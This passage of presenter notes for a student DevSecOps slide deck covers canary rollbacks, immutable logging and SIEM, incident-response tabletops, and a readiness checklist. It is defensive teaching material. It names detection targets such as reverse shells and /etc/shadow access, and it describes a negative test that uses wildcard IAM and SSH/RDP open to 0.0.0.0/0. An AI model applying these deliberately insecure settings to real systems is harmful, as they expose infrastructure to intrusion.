- **Maps to Instructor Deck:** Visual companion to Slide 24.
- **What It Explains:** 4-stage visual bar ramp: `Stage 1 (5% canary, 0.1% 5xx ✓)` → `Stage 2 (25% canary, 0.2% 5xx ✓)` → `Stage 3 (50% fault, 4.8% 5xx spike ✗ > 1%!)` → `Stage 4 (100% auto-reverted to stable v2.3.9 in <10 sec)`.
- **How to Present It:**
  > *"Notice Stage 3: the moment error rate hits 4.8%—breaching our 1% ceiling—Argo aborts and restores 100% traffic to stable `v2.3.9` in under ten seconds with zero manual intervention."*
- **Likely Q&A:** *Why pause 5 minutes between weight steps?* → To collect statistically meaningful traffic, latency, and security telemetry before increasing exposure.

---

# PART 4 — MEMBER 4 (Slides 26–36)

## Slide 26 — Centralized Logging, SIEM, Patching & Immutable Backups
- **Maps to Instructor Deck:** Slides 32–33 (Monitoring, Logging, Alerting, Patch Management & Backups).
- **What It Explains:**
  - **Immutable off-host logs (ELK, Splunk, CloudWatch + S3 Object Lock/WORM):** Prevents attackers who compromise a host from wiping `/var/log` to erase forensic tracks.
  - **Telemetry table:** Auth/IdP logs (brute force, MFA bypass), CloudTrail (IAM/S3/SG drift), Host/eBPF Falco (reverse shells, `/etc/shadow`), DB/Backups (exfil spikes, snapshot deletions).
  - **Continuous patch management & tested immutable backups:** Re-scan running digests continuously; maintain air-gapped/WORM backups and *test restores* regularly (an untested backup is a broken backup).
- **How to Present It:**
  > *"You cannot defend what you cannot see. Shipping logs off-host to immutable WORM storage protects forensic evidence from tampering, SIEM correlation cuts detection time from months to seconds, and tested immutable backups protect us against ransomware."*
- **Likely Q&A:** *Why must logs be immutable instead of just centralized?* → Even in a central bucket, compromised admin credentials can delete logs unless Object Lock (Write-Once-Read-Many) and separate account boundaries prevent deletion.

---

## Slide 27 — The 6-Stage Incident Response (IR) Lifecycle
- **Maps to Instructor Deck:** Slide 33 (IR Lifecycle: Prepare → Detect → Contain → Eradicate → Recover → Learn).
- **What It Explains:** Walks through all 6 stages and emphasizes the **closed feedback loop**: Stage 6 (**Learn — Blameless Post-Mortem**) creates new automated Semgrep/Checkov/Falco rules inside Stage 1 (**Prepare**) *and* inside Chapter 6 CI gates so the same bug class cannot recur.
- **How to Present It:**
  > *"The IR lifecycle isn't a straight line—it's a loop. Prepare, Detect, Contain, Eradicate, Recover, and Learn. The blameless post-mortem feeds new rules straight back into both Prepare and our Chapter 6 CI pipeline so we never suffer the same failure twice."*
- **Likely Q&A:** *Why "blameless" post-mortem?* → If engineers fear punishment, they hide mistakes and slow investigations. Blameless reviews fix broken systems, missing guardrails, and confusing runbooks.

---

## Slide 28 — Worked Example 7.3: Real SIEM Alert & E-Commerce IR Tabletop Timeline
- **Maps to Instructor Deck:** Slide 33 (IRP & Playbooks — concrete CloudTrail example).
- **What It Explains:** Real AWS CloudTrail JSON showing `eventName: "PutBucketAcl"` with `"x-amz-acl": "public-read"` on `orders-db-backups` from `198.51.100.42`, driving a minute-by-minute response: `T+00:00 Detect` → `T+00:03 Contain` → `T+00:12 Eradicate` → `T+00:28 Recover` → `T+24h Learn` (add AWS SCP + Checkov `CKV_AWS_20`).
- **How to Present It:**
  > *"This concrete CloudTrail event makes IR real: a temporary CI role accidentally made the backup bucket `public-read`. Our SIEM fires in under a minute, on-call contains it in 3 minutes, rotates credentials by minute 12, verifies zero exfiltration by minute 28, and closes the loop with a permanent SCP and Checkov gate the next day."*
- **Likely Q&A:** *What does `MTTD` vs `MTTR` mean here?* → `MTTD` = Mean Time to Detect (`<60 sec`); `MTTR` = Mean Time to Recover/Contain (`28 min`).

---

## Slide 29 — Real-Life Example 7.4: E-Commerce IR Tabletop Timeline (28-Min Containment)
- **Maps to Instructor Deck:** Visual companion to Slide 28 + Chapter 7 Capstone "Gotcha" check.
- **What It Explains:** Visual 5-node timeline (`T+0m → T+3m → T+12m → T+28m → T+24h`) reinforcing why rehearsing the playbook every `<6 months` catches stale phone numbers, missing IAM revoke rights, and inaccessible logs before a real breach occurs.
- **How to Present It:**
  > *"Running a tabletop exercise like this takes an hour every six months—and immediately reveals whether your team actually has the IAM permissions and log access they assume they have during a real crisis."*
- **Likely Q&A:** *What's the most common real failure discovered during tabletops?* → Engineers realizing they don't actually have IAM permissions to revoke STS sessions or lock down buckets, or finding PagerDuty/Slack contacts are outdated.

---

## Slide 30 — Live Local Execution Proof: Real Ch. 7 Validator & Checkov (Your PC!)
- **Maps to Instructor Deck:** Chapter 7 Capstone proof (automated policy enforcement).
- **What It Explains:** Shows **two genuine, unedited Windows PowerShell 7.7.1 screenshots** captured on `BLUE-BLADE` running `run_ch7_readiness_local.ps1`:
  - **`G2-1a.jpg`:** Clean config passes **`12/12` gates (`exit 0`)**, while a temporary negative test (wildcard IAM `= 2`, `0.0.0.0/0` SSH/RDP, 300-day stale IR tabletop) is **BLOCKED at `9/12` (`exit 1`)**.
  - **`G2-1b.jpg`:** Checkov scan on `chapter7-ecommerce-capstone/terraform/main.tf` showing **`25 passed, 6 failed`** — strictly noting those 6 are optional enterprise S3/SG recommendations (KMS, access logging, CRR, lifecycle, event notifications, SG attachment), with zero public buckets or wildcard IAM.
- **How to Present It:**
  > *"Slide 30 shows our live local Windows execution: our real configuration passes all 12 readiness gates, our negative test proves the validator actually blocks wildcard IAM, open SSH, and stale IR tabletops with exit code 1, and Checkov confirms 25 passing Terraform controls."*
- **Likely Q&A:** *Why be transparent about the 6 Checkov findings?* → Honest security engineering separates blocking misconfigurations (public bucket, wildcard IAM, `0.0.0.0/0` SSH) from optional enterprise enhancements (cross-region replication, KMS CMK) that can be documented with explicit risk-acceptance or added in prod.

---

## Slide 31 — Ch. 7 Capstone: E-Commerce Readiness Checklist (Part 1: IAM & Secrets)
- **Maps to Instructor Deck:** Chapter 7 Capstone Activity PDF (`Check | Category | Why It Matters`).
- **What It Explains:** Covers Checks **1–5**:
  1. Root/Admin **MFA** enabled (`IAM`)
  2. **Least Privilege IAM** — zero `*` wildcards (`IAM`)
  3. **OIDC short-lived tokens** replacing static keys (`IAM`)
  4. Dedicated **Secrets Manager / Vault** (`Secrets`)
  5. **90-day auto-rotation** of DB passwords & API keys (`Secrets`)
- **How to Present It:**
  > *"Our Chapter 7 Capstone translates the lecture into a strict 12-item go-live gate. Part 1 locks down identity and secrets: MFA, least privilege, OIDC federation, centralized secrets management, and 90-day automatic rotation."*
- **Likely Q&A:** *Why include OIDC if we already use AWS Secrets Manager?* → Secrets Manager stores *application* secrets (DB passwords, API keys); OIDC removes *CI/CD bootstrap* credentials so GitHub never needs a static IAM key to reach AWS in the first place.

---

## Slide 32 — Ch. 7 Capstone: E-Commerce Readiness Checklist (Part 2: Network & Monitoring)
- **Maps to Instructor Deck:** Chapter 7 Capstone Activity PDF (`Network`, `Monitoring`, `Recovery`).
- **What It Explains:** Covers Checks **6–11**:
  6. DB inside a **private subnet** (zero public IP)
  7. Security Groups restrict **SSH/RDP** to corporate/bastion CIDRs (never `0.0.0.0/0`)
  8. **WAF** enabled in active blocking mode at the edge
  9. **Centralized immutable logging** (CloudWatch/ELK + WORM)
  10. **Active alerts** for failed logins, priv-esc, config drift & Falco events
  11. **Immutable automated backups** with verified restore tests
- **How to Present It:**
  > *"Part 2 covers network isolation, edge filtering, visibility, and recovery—keeping the database unreachable from the internet, blocking attacks at the WAF, preserving immutable forensic logs, and guaranteeing clean restores after ransomware."*
- **Likely Q&A:** *Is having automated backups enough?* → No—you must periodically test restoring them into an isolated environment to confirm backups aren't corrupt and meet your Recovery Time Objective (RTO).

---

## Slide 33 — Ch. 7 Capstone: The 'Gotcha' Check (IR Tabletop) & Production Sign-Off
- **Maps to Instructor Deck:** Chapter 7 Capstone Activity PDF (the "Gotcha" check).
- **What It Explains:** Highlights Check **12 (`IR-01`)**: *"IR Playbook has been tested via a tabletop exercise in the last 6 months."* Explains why engineers forget it (they assume a PDF playbook is enough) and why our `validate_readiness.py` script enforces `last_tabletop_days_ago <= 180` as a hard release gate.
- **How to Present It:**
  > *"This is the famous 'Gotcha' check: engineers tick every cloud box and forget to practice their Incident Response playbook. A plan on paper collapses under crisis pressure, so we automate it as Gate #12: if the last tabletop was over 180 days ago, production sign-off is blocked."*
- **Likely Q&A:** *How often should tabletops run in a fast-moving fintech or e-commerce org?* → At least every 6 months (and whenever major architecture, cloud regions, or on-call staff change).

---

## Slide 34 — Production Cloud Reference Architecture (Zero-Trust Defense-in-Depth)
- **Maps to Instructor Deck:** Slides 29–33 synthesized into one complete architecture diagram.
- **What It Explains:** Shows the full layered cloud path from left to right:
  `Public Internet (:443 only)` → `Edge WAF & DDoS` → `Public Subnet (ALB + SSM Bastion)` → `Private App Subnet (Non-Root Pods + OPA/Kyverno + Falco eBPF)` → `Private DB Subnet (SG :5432 Only + WORM Backups)` — flanked by **Secrets/OIDC** and **SIEM/WORM Logging**, anchored by the **6-Stage IR bar**.
- **How to Present It:**
  > *"Everything from Chapter 7 fits together in this single Zero-Trust reference architecture. No single control is trusted alone—an attacker has to defeat WAF, ALB, Kubernetes admission policies, eBPF runtime detection, network segmentation, least-privilege IAM, and immutable backups."*
- **Likely Q&A:** *Why is there no SSH port 22 open from the internet?* → Admin access goes strictly through VPN/SSM Session Manager bastion with short-lived MFA-protected identity—eliminating brute-force scanning completely.

---

## Slide 35 — Integrated DevSecOps Synthesis & Key Takeaways
- **Maps to Instructor Deck:** Full synthesis of Chapters 6 & 7.
- **What It Explains:** Distills the entire 35-slide presentation into 3 memorable pillars:
  1. **Automate Pipeline (Ch. 6):** Turn siloed Toolboxes into blocking Toolchains; Hard Gate fixable Critical/High, Soft Gate Med/Low via SARIF; prioritize with `CVSS × EPSS × KEV`.
  2. **Harden Ops (Ch. 7):** Default-deny VPC, least-privilege IAM (zero `*`), Vault/OIDC, Kyverno Admission Control + Falco eBPF.
  3. **Assume Breach & Cut MTTR:** Immutable WORM logs, SIEM alerts, tested backups, Canary/Blue-Green rollbacks, and `<6`-month IR tabletops.
- **How to Present It:**
  > *"If you remember just one line from our presentation: Shift-Left Automation plus Hardened Runtime plus Tested Incident Response equals Resilient Software."*
- **Likely Q&A:** *If a startup only has budget for 3 controls tomorrow, which 3 first?* → (1) Gitleaks + branch protection on `main`, (2) MFA + least-privilege IAM (no `*`, private DB), and (3) centralized alerts + tested immutable backups.

---

## Slide 36 — Standalone Group Repo Live Proof (Ch. 6 PowerShell + 3/3 Green Actions)
- **Maps to Instructor Deck:** Bonus end-to-end live verification closing slide.
- **What It Explains:** Shows the final proof trio from our standalone public repo `https://github.com/nebyu11/ssd-group-ch6-ch7-DBU-00951-17`:
  - **`G1-1a.jpg` (User PowerShell 7.7.1):** Ch. 6 Fintech unit tests `5/5`, live `/health` & `/fee`, negative `-10` returning `HTTP 400`, `TRIVY EXIT CODE: 0`.
  - **`G1-1b.jpg` (User PowerShell 7.7.1):** Semgrep SAST `0 findings (0 blocking)`, `SEMGREP EXIT CODE: 0` (noting our real debugging catch stripping a hidden UTF-8 BOM from `sqli_local.yml`!).
  - **`G1-5.png` (GitHub Actions Run `#51303996083`):** All **3/3 jobs green** (`Build, Test & Hard Gate (48s)` → `OWASP ZAP DAST Scan (1m 6s)` + `Ch7 Production Readiness Validator (5s)`).
- **How to Present It:**
  > *"To close, here is our standalone group repo running live end to end—both locally in Windows PowerShell 7.7.1 and on GitHub Actions with all three jobs green, including the dependent ZAP DAST stage. Thank you—we are ready for your questions."*
- **Likely Q&A:** *What real technical bug did you hit running locally?* → A hidden UTF-8 BOM (`EF BB BF`) at the start of `sqli_local.yml` caused Semgrep to exit `7` (`missing 'rules' key`) under PowerShell 7.7.1; stripping the BOM resolved it cleanly to `exit 0`.
